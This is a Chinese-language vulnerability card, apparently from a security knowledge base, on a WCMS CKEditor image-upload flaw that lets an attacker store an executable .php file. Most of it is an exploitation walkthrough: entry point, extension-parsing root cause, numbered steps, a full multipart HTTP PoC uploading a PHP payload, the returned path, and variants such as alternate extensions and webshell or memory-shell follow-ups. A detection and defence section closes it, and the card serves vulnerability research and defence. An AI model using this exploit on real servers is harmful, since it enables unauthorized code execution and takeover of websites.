---
id: web-php-rce-wcms-article-upload-extension-control-rce
title: WCMS 文章编辑器图片上传任意文件上传 RCE：后缀取文件名首个点后内容 + 恒定日期随机名，PHP 载荷落 static/attached 直接解析
type: scenario
domain: web
path: web/php/rce
technique: wcms-article-upload-extension-control-rce
tags:
- php
- wcms
- webshell
- file-upload
- rce
- ckeditor
- extension-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1045
  verified_at: '2026-12-10T14:55:38+08:00'
  notes: 已对照原文与27张图核对；入口articleadmin/upload、substr取首点后后缀、date(YmdHi)+随机前缀命名、static/attached落盘、1MB限制与test.php上传成功执行phpinfo的PoC均与图证一致；图14显示存在getImageSize检查但纯PHP载荷仍通过，卡内已如实标注该未展开点
url: /docs/web/php/rce/web-php-rce-wcms-article-upload-extension-control-rce/
draft: false
kb_aliases:
- WCMS 任意文件上传
- WCMS getshell
- CKEditor 图片上传 getshell
- ArticleadminController upload
- static/attached 上传
- 后缀可控 webshell
---

## 一句话结论

WCMS 后台文章编辑器的 CKEditor 图片上传接口 `index.php?articleadmin/upload` 把上传文件名交给 `Image::upload()` 处理：后缀直接 `substr($name, strpos($name, ".") + 1)` 取“文件名第一个点之后的全部内容”，大小写与类型不做扩展名白名单，重命名为 `date("YmdHi") + 随机前缀 + "." + 后缀` 后 `move_uploaded_file` 落到 `static/attached/image/<Ym>/`；攻击者以图片类型上传 `test.php` 即可得到可解析的 PHP 文件，示例载荷 `<?php phpinfo();?>` 上传后访问即执行。

## 原理

- **入口链路**：`ArticleadminController::upload()` 实例化 `ArticleService` 并调用 `$ser->upload($_POST['type'])`；Service 经 `thumb($_FILES['upload'], 'image')` 调用图片类的 `upload($files, $path, $isWater)`。CKEditor 的“图像属性 → 上传”对话框（或直接构造 multipart 请求）都走同一入口。
- **后缀可控**：`$fileType = substr($name, strpos($name, ".") + 1)` 只取第一个点之后的部分，既没有 lowercase+白名单，也没有对多个点/双扩展名做规范化；文件名中的点之前放什么、之后写什么完全由上传者决定，`test.php` 的后缀即 `php`。
- **命名与落盘**：`newName = date("YmdHi") . $prefix . "." . $fileType`（`$prefix` 为 `getRandPrefix()` 随机串），保存路径 `getcwd() . "/static/attached/" . $path . "/" . date("Ym")`，目录 `mkdir(..., 0777, true)`；`move_uploaded_file` 直接移动临时文件。响应中回显 `./static/attached/image/<Ym>/<name>`（经 CKEditor `callFunction` 包装）。
- **内容检测的失效点**：代码在移动文件前调用了 `getImageSize($tmp_name)` 并在返回失败时提前 `return`，但原文实测把一个仅含 `<?php phpinfo();?>`、Content-Type 标为 `image/png` 的 `test.php` 上传成功，说明该检测（或其对失败分支的处理）并未有效拦截非图片内容；具体实现细节原文未展开，判断以免杀/检查绕过为前提。
- **为什么能 RCE**：上传目录 `static/attached/image/` 位于 Web 根下且可被 PHP 解析，落盘后缀为 `.php`，访问即执行；上传不需要文件内容为合法图片，也没有“上传目录禁止执行”的部署约束。
- **前提**：能进入后台文章编辑器（原文通过注册新用户后把数据库中 `groupid` 改为 1 获得后台权限登录），或接口本身缺少鉴权的场景。

## 触发条件

- 目标为 WCMS（原文环境 PHP 5.3.29 + Apache 2.4.39，源码 install.php 安装）。
- 攻击者拥有后台文章编辑权限（后台账号或通过改库/弱口令等方式获得），能访问 `index.php?articleadmin/upload`。
- `static/attached/` 目录可写且 Web 服务器会解析其下的 `.php` 文件（默认部署）。
- 上传的大小 ≤1MB（代码限制 1048576 字节）。

## 利用步骤

1. 登录后台，进入文章编辑页面，打开 CKEditor 的“图像属性 → 上传”，或直接构造对 `index.php?articleadmin/upload/?&CKEditor=container&CKEditorFuncNum=1` 的 multipart POST。
2. 文件字段名 `upload`，文件名 `test.php`，Content-Type 任意（示例 `image/png`），内容为 `<?php phpinfo();?>`（或任意 webshell）。
3. 从响应 `window.parent.CKEDITOR.tools.callFunction(1,'./static/attached/image/<Ym>/<name>','')` 中取得落盘路径。
4. 访问 `http://target/static/attached/image/<Ym>/<name>`，确认 PHP 执行（phpinfo/命令回显）。
5. 后续按需换成短小 webshell 或内存马；注意文件名为“日期+随机前缀”，需要从响应中记录。

## PoC

```http
POST /index.php?articleadmin/upload/?&CKEditor=container&CKEditorFuncNum=1 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary4SPbAZcuOIKM83vr
Cookie: PHPSESSID=<后台会话>

------WebKitFormBoundary4SPbAZcuOIKM83vr
Content-Disposition: form-data; name="upload"; filename="test.php"
Content-Type: image/png

<?php phpinfo();?>
------WebKitFormBoundary4SPbAZcuOIKM83vr--
```

```text
# 响应（CKEditor 回调）
<script type="text/javascript">window.parent.CKEDITOR.tools.callFunction(
  1,'./static/attached/image/202503/202503192341f7ro.php','');</script>

# 访问 http://target/static/attached/image/202503/202503192341f7ro.php
# => PHP Version 5.3.29 页面（phpinfo）
```

说明：原文实测上传成功并执行 phpinfo；随机前缀/日期按上传时刻变化，PoC 未在本机复跑。

## 变体与关联

- 变体：后缀换成 `.php5`、`.phtml` 等可解析后缀；若服务器按扩展名白名单，可尝试双扩展名/解析漏洞类手法（见文件上传目录既有卡）。
- 变体：入口不限于 CKEditor，凡调用同一 `Image::upload` 的功能点（文章/广告/会员头像等）都可复用。
- 关联：[[web-php-rce-twcms-webdir-htaccess-sethandler-jpg-webshell]]（另一 PHP CMS 的上传+解析利用）；`web/generic/file-upload` 下「后缀可控/无内容检测」类卡的通用绕过与防御思路可对照使用。
- 边界：上传目录禁止 PHP 解析、扩展名白名单、内容真实性校验（getimagesize 有效实现）、后台弱口令修复等任一生效即可阻断。

## 检测与防御

- 检测：后台出现 `index.php?articleadmin/upload` 的多部分上传且文件名为 `.php` 等脚本后缀；`static/attached/` 下出现当日新写 PHP 文件；CKEditor 回调响应中出现脚本扩展名路径。
- 检测（代码审计）：聚焦 `substr($name, strpos($name, ".") + 1)` 后缀提取、无白名单、`move_uploaded_file` 落 Web 目录的组合；`getImageSize` 的失败分支是否真的 return、是否校验 `getimagesize` 返回值。
- 防御：上传扩展名强白名单 + MIME/魔数双重校验 + 重命名为无执行权限后缀；`static/attached/` 目录关闭 PHP 解析（`php_admin_flag engine off` / nginx 不转发给 php-fpm）；后台鉴权与改密，禁止通过改库提权。
